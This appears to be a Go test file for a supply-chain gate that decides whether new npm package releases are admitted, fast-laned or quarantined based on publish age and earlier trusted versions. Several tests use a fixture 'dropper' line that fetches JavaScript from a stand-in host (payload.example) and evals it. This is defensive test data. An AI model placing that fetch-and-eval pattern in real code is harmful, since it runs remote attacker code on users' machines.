// serves as a baseline. A release that passes is still used, and a lockfile
// seed is trusted as before.
func TestAdmissionsFromBeforeTheYoungCheckAreVerifiedAgain(t *testing.T) {
	now := time.Now()
	dropper := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	clean := "module.exports = (x) => x + %d;\n"
	withNet := `module.exports = () => fetch("https://api.example/v%d");`

	cases := []struct {
		name   string
		src    map[string]string    // index.js per version, formatted with the patch number
		ages   map[string]time.Time // zero leaves the version out of the time map
		seeded map[string]string    // version -> baseline source of its ADMITTED record
		want   string               // empty: whatever a fresh store decides, which must not be the fast lane
		after  map[string]model.DecisionRecord
	}{
		{
			name: "dropper admitted on its own",
			src:  map[string]string{"1.0.0": clean, "1.0.1": dropper, "1.0.2": dropper, "1.0.3": dropper},
			ages: map[string]time.Time{
				"1.0.0": now.Add(-30 * 24 * time.Hour),
				"1.0.1": now.Add(-30 * time.Minute),
				"1.0.2": now.Add(-20 * time.Minute),
				"1.0.3": now.Add(-10 * time.Minute),
			},
			seeded: map[string]string{"1.0.1": "standalone_clean", "1.0.2": "standalone_clean"},
			after: map[string]model.DecisionRecord{
				"1.0.1": {State: model.TrustObserved},
				"1.0.2": {State: model.TrustObserved},
			},
		},
		{
			name: "dropper of unknown age",
			src:  map[string]string{"1.0.0": clean, "1.0.1": dropper, "1.0.2": dropper, "1.0.3": dropper},
			ages: map[string]time.Time{
				"1.0.0": now.Add(-30 * 24 * time.Hour),
				"1.0.3": now.Add(-10 * time.Minute),
			},
			seeded: map[string]string{"1.0.1": "standalone_clean", "1.0.2": "cached_admitted"},
			after: map[string]model.DecisionRecord{
				"1.0.1": {State: model.TrustObserved},
				"1.0.2": {State: model.TrustObserved},
			},
		},
		{
			name: "clean release passes again",
			src:  map[string]string{"1.0.0": clean, "1.0.1": clean, "1.0.2": clean},
			ages: map[string]time.Time{
				"1.0.0": now.Add(-30 * 24 * time.Hour),
				"1.0.1": now.Add(-2 * time.Hour),
				"1.0.2": now.Add(-1 * time.Hour),
			},
			seeded: map[string]string{"1.0.1": "standalone_clean"},
			want:   string(model.DecisionAllowFastLane),
			// Rewritten under the current rules, so it is not checked again.
			after: map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted, TrustRules: trustRules}},
		},
		{
			name: "young lockfile seed",
			src:  map[string]string{"1.0.0": clean, "1.0.1": withNet, "1.0.2": withNet},
			ages: map[string]time.Time{
				"1.0.0": now.Add(-30 * 24 * time.Hour),
				"1.0.1": now.Add(-2 * time.Hour),
				"1.0.2": now.Add(-1 * time.Hour),
			},
			seeded: map[string]string{"1.0.1": "lockfile_seed"},
			want:   string(model.DecisionAllowFastLane),
			after:  map[string]model.DecisionRecord{"1.0.1": {State: model.TrustAdmitted}},
		},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pkg := fmt.Sprintf("legacy-admitted-%d", i)
			versions := map[string]timedVersion{}
			latest := ""
			for ver, src := range tc.src {
				patch := ver[len(ver)-1:]
				versions[ver] = timedVersion{
					tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(src, patch[0]-'0')}),
					publishedAt: tc.ages[ver],
				}
				if latest == "" || semver.Compare(ver, latest) > 0 {
					latest = ver
				}
			}
			reg := newTimedRegistry(t, pkg, latest, versions)

			want := tc.want
			if want == "" {
				want = coldDecision(t, reg.URL, pkg, latest)
				if want == string(model.DecisionAllowFastLane) {
					t.Fatalf("fresh store fast-laned %s; the case does not test anything", latest)
				}
			}

			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			for ver, src := range tc.seeded {
				seedAdmitted(t, st, pkg, ver, versions[ver], src)
			}
			if got := warmDecision(t, st, reg.URL, pkg, latest); got != want {
				t.Fatalf("%s over the earlier version's records got %s, want %s", latest, got, want)
			}
			for ver, want := range tc.after {
				rec, err := st.GetDecision(pkg, ver)
				if err != nil || rec == nil || rec.State != want.State || rec.TrustRules != want.TrustRules {
					t.Fatalf("%s: record %+v (err %v), want state %s with trust rules %d", ver, rec, err, want.State, want.TrustRules)
				}
			}
		})
	}
}

// TestFallbackSkipsAdmissionsThatNeedVerifying covers the store fallback the
// predecessor walk ends in. The walk spends its four hops on young copies of a
// dropper, so it never reaches the young 1.0.1 that an earlier version
// admitted. The fallback cannot verify anything and must not hand out that
// record either; it falls back to the aged 1.0.0 instead.
func TestFallbackSkipsAdmissionsThatNeedVerifying(t *testing.T) {
	now := time.Now()
	pkg := "legacy-fallback"
	dropper := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`
	versions := map[string]timedVersion{
		"1.0.0": {
			tgz:         buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"}),
			publishedAt: now.Add(-30 * 24 * time.Hour),
		},
	}
	for patch := 1; patch <= 6; patch++ {
		ver := fmt.Sprintf("1.0.%d", patch)
		versions[ver] = timedVersion{
			tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(dropper, patch)}),
			publishedAt: now.Add(time.Duration(patch-7) * 10 * time.Minute),
		}
	}
	reg := newTimedRegistry(t, pkg, "1.0.6", versions)

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	seedAdmitted(t, st, pkg, "1.0.0", versions["1.0.0"], "standalone_clean")
	seedAdmitted(t, st, pkg, "1.0.1", versions["1.0.1"], "standalone_clean")

	if got := warmDecision(t, st, reg.URL, pkg, "1.0.6"); got != string(model.DecisionQuarantine) {
		t.Fatalf("1.0.6 got %s, want QUARANTINE against the aged 1.0.0", got)
	}
	events, err := st.QueryAudit(1)
	if err != nil || len(events) != 1 {
		t.Fatalf("audit: %v (%d events)", err, len(events))
	}
	if ev := events[0]; ev.NewVersion != "1.0.6" || ev.PrevVersion != "1.0.0" {
		t.Fatalf("1.0.6 was judged against %q, want the aged 1.0.0", ev.PrevVersion)
	}
}

// TestYoungReleaseAdmittedByThisVersionKeepsItsTrust checks that the records
// this version writes are not verified again. 1.0.1 adds a capability and is
// approved by the operator; 1.0.2 repeats it and is admitted against that
// approval. Checked against the aged 1.0.0 on its own, 1.0.2 would fail, so
// verifying it again would demote it on every request for 72h. It must keep
// serving as the baseline for 1.0.3 instead.
func TestYoungReleaseAdmittedByThisVersionKeepsItsTrust(t *testing.T) {
	now := time.Now()
	pkg := "approved-chain"
	withNet := `module.exports = () => fetch("https://api.example/v%d");`
	versions := map[string]timedVersion{
		"1.0.0": {
			tgz:         buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"}),
			publishedAt: now.Add(-30 * 24 * time.Hour),
		},
	}
	for patch := 1; patch <= 3; patch++ {
		ver := fmt.Sprintf("1.0.%d", patch)
		versions[ver] = timedVersion{
			tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(withNet, patch)}),
			publishedAt: now.Add(time.Duration(patch-4) * time.Hour),
		}
	}
	reg := newTimedRegistry(t, pkg, "1.0.3", versions)

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := st.PutApproval(model.ApprovalRecord{
		Package:    pkg,
		Version:    "1.0.1",
		SHA512:     store.SHA512Hex(versions["1.0.1"].tgz),
		ApprovedBy: "secops",
		ApprovedAt: now,
	}); err != nil {
		t.Fatal(err)
	}
	if got := warmDecision(t, st, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("1.0.2 got %s, want ALLOW_FAST_LANE against the approved 1.0.1", got)
	}
	if got := warmDecision(t, st, reg.URL, pkg, "1.0.3"); got != string(model.DecisionAllowFastLane) {
		t.Fatalf("1.0.3 got %s, want ALLOW_FAST_LANE", got)
	}
	if rec, err := st.GetDecision(pkg, "1.0.2"); err != nil || rec == nil || rec.State != model.TrustAdmitted {
		t.Fatalf("1.0.2 record %+v (err %v), want it still ADMITTED", rec, err)
	}
	events, err := st.QueryAudit(1)
	if err != nil || len(events) != 1 {
		t.Fatalf("audit: %v (%d events)", err, len(events))
	}
	if ev := events[0]; ev.NewVersion != "1.0.3" || ev.PrevVersion != "1.0.2" {
		t.Fatalf("1.0.3 was judged against %q, want 1.0.2", ev.PrevVersion)
	}
}

// TestStoredFingerprintWithoutPublishTimeTakesItFromThePackument starts from a
// store whose fingerprint of 1.0.0 has no publish time, as when the registry
// sent no time map when 1.0.0 was first inspected. The registry now says 1.0.0
// is 30 days old. The stored time used to win, so 1.0.0 stayed of unknown age:
// an ADMITTED record of it written before trust rules revision 1 was verified
// again, found no older release to verify against, and dropped to OBSERVED for
// good with a reason saying 1.0.0 was younger than 72h, and the store fallback
// passed it over. 1.0.0 must be treated as if its fingerprint had the
// packument's time, whether the walk reaches it, only the fallback does, or the
// earlier failure left it OBSERVED. A release with no publish time in the
// packument either is still of unknown age, and the reason says so.
func TestStoredFingerprintWithoutPublishTimeTakesItFromThePackument(t *testing.T) {
	now := time.Now()
	aged := now.Add(-30 * 24 * time.Hour)
	clean := "module.exports = (x) => x + %d;\n"
	withNet := `const https = require("https"); module.exports = (u) => https.get(u + "%d");`
	dropper := `fetch("https://payload.example/stage2.js").then(r => r.text()).then(src => eval(src)); module.exports = (x) => x + %d;`

	// Four young droppers use up the walk's hops, so only the fallback can
	// reach 1.0.0.
	fallbackSrc := map[string]string{"1.0.0": clean}
	fallbackAges := map[string]time.Time{"1.0.0": aged}
	for patch := 1; patch <= 6; patch++ {
		ver := fmt.Sprintf("1.0.%d", patch)
		fallbackSrc[ver] = dropper
		fallbackAges[ver] = now.Add(time.Duration(patch-7) * 10 * time.Minute)
	}

	cases := []struct {
		name       string
		src        map[string]string    // index.js per version, formatted with the patch number
		ages       map[string]time.Time // packument publish times; zero leaves a version out
		observed   bool                 // 1.0.0's record is OBSERVED instead of the old ADMITTED one
		request    string
		wantPrev   string           // the baseline the request is judged against
		wantState  model.TrustState // 1.0.0's record afterwards
		wantReason string           // part of 1.0.0's record reason
	}{
		{
			name:       "aged in the packument",
			src:        map[string]string{"1.0.0": withNet, "1.0.1": withNet},
			ages:       map[string]time.Time{"1.0.0": aged, "1.0.1": now.Add(-time.Hour)},
			request:    "1.0.1",
			wantPrev:   "1.0.0",
			wantState:  model.TrustAdmitted,
			wantReason: "admitted by an earlier version",
		},
		{
			name:       "aged in the packument, reached by the fallback",
			src:        fallbackSrc,
			ages:       fallbackAges,
			request:    "1.0.6",
			wantPrev:   "1.0.0",
			wantState:  model.TrustAdmitted,
			wantReason: "admitted by an earlier version",
		},
		{
			name:       "aged in the packument, left OBSERVED",
			src:        map[string]string{"1.0.0": withNet, "1.0.1": withNet},
			ages:       map[string]time.Time{"1.0.0": aged, "1.0.1": now.Add(-time.Hour)},
			observed:   true,
			request:    "1.0.1",
			wantPrev:   "1.0.0",
			wantState:  model.TrustAdmitted,
			wantReason: "predecessor passed standalone baseline check",
		},
		{
			name:       "no publish time anywhere",
			src:        map[string]string{"1.0.0": withNet, "1.0.1": withNet},
			ages:       map[string]time.Time{"1.0.1": now.Add(-time.Hour)},
			request:    "1.0.1",
			wantPrev:   "",
			wantState:  model.TrustObserved,
			wantReason: "predecessor 1.0.0 has no publish time and has no older release to verify against",
		},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pkg := fmt.Sprintf("stale-time-%d", i)
			versions := map[string]timedVersion{}
			for ver, src := range tc.src {
				patch := ver[len(ver)-1:]
				versions[ver] = timedVersion{
					tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(src, patch[0]-'0')}),
					publishedAt: tc.ages[ver],
				}
			}
			reg := newTimedRegistry(t, pkg, tc.request, versions)

			for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
				opts, err := policy.OptionsForProfile(prof)
				if err != nil {
					t.Fatal(err)
				}
				// run requests tc.request twice over a new store whose
				// fingerprint of 1.0.0 has storedAt as its publish time, and
				// returns the decision, the baseline it was judged against and
				// 1.0.0's record afterwards.
				run := func(storedAt time.Time) (string, string, model.DecisionRecord) {
					st, err := store.New(t.TempDir())
					if err != nil {
						t.Fatal(err)
					}
					v100 := versions["1.0.0"]
					seedAdmitted(t, st, pkg, "1.0.0", timedVersion{tgz: v100.tgz, publishedAt: storedAt}, "standalone_clean")
					if tc.observed {
						if err := st.PutDecision(model.DecisionRecord{
							Package: pkg,
							Version: "1.0.0",
							SHA512:  store.SHA512Hex(v100.tgz),
							State:   model.TrustObserved,
							Reason:  "observed as candidate predecessor",
						}); err != nil {
							t.Fatal(err)
						}
					}
					cfg := func(c *Config) { c.Engine = policy.NewEngine(opts); c.Store = st }
					first := coldDecisionWith(t, reg.URL, pkg, tc.request, cfg)
					if again := coldDecisionWith(t, reg.URL, pkg, tc.request, cfg); again != first {
						t.Fatalf("%s: %s got %s, then %s", prof, tc.request, first, again)
					}
					events, err := st.QueryAudit(1)
					if err != nil || len(events) != 1 || events[0].NewVersion != tc.request {
						t.Fatalf("%s: audit: %v (%+v)", prof, err, events)
					}
					rec, err := st.GetDecision(pkg, "1.0.0")
					if err != nil || rec == nil {
						t.Fatalf("%s: 1.0.0 record: %v", prof, err)
					}
					return first, events[0].PrevVersion, *rec
				}
				want, _, wantRec := run(tc.ages["1.0.0"])
				got, prev, rec := run(time.Time{})
				if got != want || prev != tc.wantPrev {
					t.Fatalf("%s: %s got %s against %q, want %s against %q as when 1.0.0's fingerprint has its publish time",
						prof, tc.request, got, prev, want, tc.wantPrev)
				}
				if rec.State != wantRec.State || rec.TrustRules != wantRec.TrustRules || rec.Reason != wantRec.Reason ||
					rec.State != tc.wantState || !strings.Contains(rec.Reason, tc.wantReason) {
					t.Fatalf("%s: 1.0.0 is now %s, trust rules %d (%q), want %s, trust rules %d (%q) containing %q",
						prof, rec.State, rec.TrustRules, rec.Reason, wantRec.State, wantRec.TrustRules, wantRec.Reason, tc.wantReason)
				}
			}
		})
	}
}

// TestEsutilsUTF16PolyfillFastLanesAndAgedBurstStillAnchorsEarlier verifies
// both halves of #165: (1) esutils@2.0.3's UTF-16 surrogate-pair fromCodePoint
// polyfill does not falsely emit DYNAMIC_REFLECTION so 2.0.2 is admitted as a
// clean aged baseline and 2.0.3 fast-lanes, and (2) an aged rapid-fire burst
// of sensitive releases (within 72h of each other) still skips the burst and
// anchors on the pre-burst release 1.0.0.
func TestEsutilsUTF16PolyfillFastLanesAndAgedBurstStillAnchorsEarlier(t *testing.T) {
	now := time.Now()
	const pkg = "esutils-like"
	obfOnly := `var re = /[\xAA\xB5\xBA\xC0-\xD6\xD8-\xF6\xF8-\u02C1\u02C6-\u02D1\u02E0-\u02E4\u02EC\u02EE\u0370-\u0374\u0376\u0377\u037A-\u037D\u037F\u0386\u0388-\u038A\u038C\u038E-\u03A1\u03A3-\u03F5\u03F7-\u0481]/; exports.ok = re;` + "\n"
	withUTF16 := obfOnly + `function fromCodePoint(cp) { if (cp <= 0xFFFF) { return String.fromCharCode(cp); } var cu1 = String.fromCharCode(Math.floor((cp - 0x10000) / 0x400) + 0xD800); var cu2 = String.fromCharCode(((cp - 0x10000) % 0x400) + 0xDC00); return cu1 + cu2; } exports.fromCodePoint = fromCodePoint;` + "\n"

	mk := func(ver, body string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"lib/code.js": body})
	}
	base2x := now.Add(-365 * 24 * time.Hour)
	reg := newTimedRegistry(t, pkg, "2.0.3", map[string]timedVersion{
		"1.1.6": {tgz: mk("1.1.6", obfOnly), publishedAt: base2x.Add(-120 * 24 * time.Hour)},
		"2.0.0": {tgz: mk("2.0.0", withUTF16+"// 2.0.0\n"), publishedAt: base2x},
		"2.0.1": {tgz: mk("2.0.1", withUTF16+"// 2.0.1\n"), publishedAt: base2x.Add(46 * time.Hour)},
		"2.0.2": {tgz: mk("2.0.2", withUTF16+"// 2.0.2\n"), publishedAt: base2x.Add(46*time.Hour + 11*time.Minute)},
		"2.0.3": {tgz: mk("2.0.3", withUTF16+"// 2.0.3\n"), publishedAt: now.Add(-30 * 24 * time.Hour)},
	})

	for _, prof := range []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict} {
		t.Run("esutils/"+string(prof), func(t *testing.T) {
			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			opts, err := policy.OptionsForProfile(prof)
			if err != nil {
				t.Fatal(err)
			}
			got := coldDecisionWith(t, reg.URL, pkg, "2.0.3", func(c *Config) {
				c.Store = st
				c.Engine = policy.NewEngine(opts)
			})
			if got != string(model.DecisionAllowFastLane) {
				t.Fatalf("%s: got %s, want ALLOW_FAST_LANE", prof, got)
			}
			events, err := st.QueryAudit(1)
			if err != nil || len(events) != 1 {
				t.Fatalf("audit: %v (%d events)", err, len(events))
			}
			if events[0].PrevVersion != "2.0.2" {
				t.Fatalf("%s: judged against %q, want 2.0.2", prof, events[0].PrevVersion)
			}
		})
	}

	t.Run("aged_sleeper_burst_still_quarantines", func(t *testing.T) {
		const bpkg = "aged-burst-sleeper"
		clean := "module.exports = (x) => x + 1;\n"
		evil := `const https = require("https"); exports.get = () => https.get(process.env.API_URL);` + "\n"
		bmk := func(ver, body string) []byte {
			return buildTestTarball(t, bpkg, ver, nil, map[string]string{"index.js": body})
		}
		burstAt := now.Add(-30 * 24 * time.Hour)
		breg := newTimedRegistry(t, bpkg, "1.0.3", map[string]timedVersion{
			"1.0.0": {tgz: bmk("1.0.0", clean), publishedAt: now.Add(-60 * 24 * time.Hour)},
			"1.0.1": {tgz: bmk("1.0.1", evil+"// 1\n"), publishedAt: burstAt},
			"1.0.2": {tgz: bmk("1.0.2", evil+"// 2\n"), publishedAt: burstAt.Add(time.Hour)},
			"1.0.3": {tgz: bmk("1.0.3", evil+"// 3\n"), publishedAt: now.Add(-time.Hour)},
		})
		if got := coldDecision(t, breg.URL, bpkg, "1.0.3"); got != string(model.DecisionQuarantine) {
			t.Fatalf("aged sleeper burst got %s, want QUARANTINE", got)
		}
	})
}

// TestSemverNewerPrereleaseNeverChosenAsAnchor ensures that when
// semver.Predecessors puts a prerelease like 0.35.6-rc.0 after a stable
// predecessor 0.35.5, 0.35.6-rc.0 is not treated as an older continuity anchor
// for 0.35.5.
func TestSemverNewerPrereleaseNeverChosenAsAnchor(t *testing.T) {
	now := time.Now()
	const pkg = "prerelease-order-anchor"
	envNet := `const https = require("https"); exports.get = () => https.get(process.env.API_URL);` + "\n"
	mk := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": envNet + "// " + ver + "\n"})
	}
	// Only 0.35.5 and 0.35.6-rc.0 precede 0.35.6; neither has an older release
	// strictly before 0.35.5, so 0.35.5 must not anchor on the newer 0.35.6-rc.0.
	reg := newTimedRegistry(t, pkg, "0.35.6", map[string]timedVersion{
		"0.35.5":      {tgz: mk("0.35.5"), publishedAt: now.Add(-30 * 24 * time.Hour)},
		"0.35.6-rc.0": {tgz: mk("0.35.6-rc.0"), publishedAt: now.Add(-14 * 24 * time.Hour)},
		"0.35.6":      {tgz: mk("0.35.6"), publishedAt: now.Add(-10 * 24 * time.Hour)},
	})
	if got := coldDecision(t, reg.URL, pkg, "0.35.6"); got != string(model.DecisionQuarantine) {
		t.Fatalf("0.35.5 must not anchor on newer 0.35.6-rc.0; got %s, want QUARANTINE", got)
	}
}
